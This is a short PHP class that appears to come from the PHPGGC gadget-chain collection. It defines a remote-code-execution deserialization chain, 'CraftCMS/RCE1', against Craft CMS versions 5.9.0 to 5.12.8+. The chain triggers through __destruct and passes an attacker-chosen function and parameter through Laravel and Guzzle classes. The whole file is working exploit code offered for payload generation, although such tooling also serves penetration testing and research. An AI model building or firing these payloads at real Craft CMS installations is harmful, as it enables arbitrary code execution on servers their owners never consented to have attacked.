<?php

namespace GadgetChain\CraftCMS;

class RCE1 extends \PHPGGC\GadgetChain\RCE\FunctionCall
{
    public static $version = '5.9.0 <= 5.12.8+';
    public static $vector = '__destruct';
    public static $author = 'Valentin Lobstein (Chocapikk)';
    public static $information = 'Needs guzzlehttp/guzzle 6.x or 7.x, which Craft CMS 5 installs.
    The last step, HandlerStack::resolve(), comes from Guzzle/RCE2 by mir-hossein.';

    public function generate(array $parameters)
    {
        return new \Illuminate\Support\Sleep(
            $parameters['function'],
            $parameters['parameter']
        );
    }
}
